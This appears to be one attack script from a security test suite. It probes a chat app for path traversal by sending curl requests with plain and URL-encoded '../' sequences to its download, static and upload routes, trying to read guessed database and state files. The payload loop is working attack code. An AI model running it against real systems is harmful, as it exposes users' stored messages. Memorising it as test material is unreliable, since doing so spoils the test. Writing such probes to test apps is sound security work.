#!/usr/bin/env bash
# Attack: path traversal to the app's own storage.
#
# The app keeps its database and uploads as files under /app. Routes that turn
# part of the URL into a file path (the file download and the static files of
# the web UI) can be walked out of their folder with "../". The outsider asks
# for the usual database and upload paths that way. The database holds every
# message, so one hit exposes everything, deleted rows included.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider)
get(){ curl -s --path-as-is --max-time "$T" -H "Authorization: Bearer $t" "$APP_URL$1"; echo; }
targets="data/huddle.db data/huddle.sqlite3 data/app.db data/data.json data/db.sqlite3 huddle.db huddle.sqlite3 data.json app.db db.sqlite3 chat.db slack.db data/slack.db data/chat.db data/state.json state.json dump.rdb data/dump.rdb"
for f in $targets; do
  for up in "../" "../../" "..%2f" "..%2f..%2f" "%2e%2e/" "%2e%2e%2f%2e%2e%2f" "....//"; do
    get "/api/files/$up$f/download"
    get "/api/files/$up$f"
    get "/static/$up$f"
    get "/assets/$up$f"
    get "/$up$f"
    get "/uploads/$up$f"
  done
  get "/$f"; get "/app/$f"; get "/static/$f"
  get "/api/files/download?path=/app/$f"; get "/api/files/download?file=../$f"
done | flags
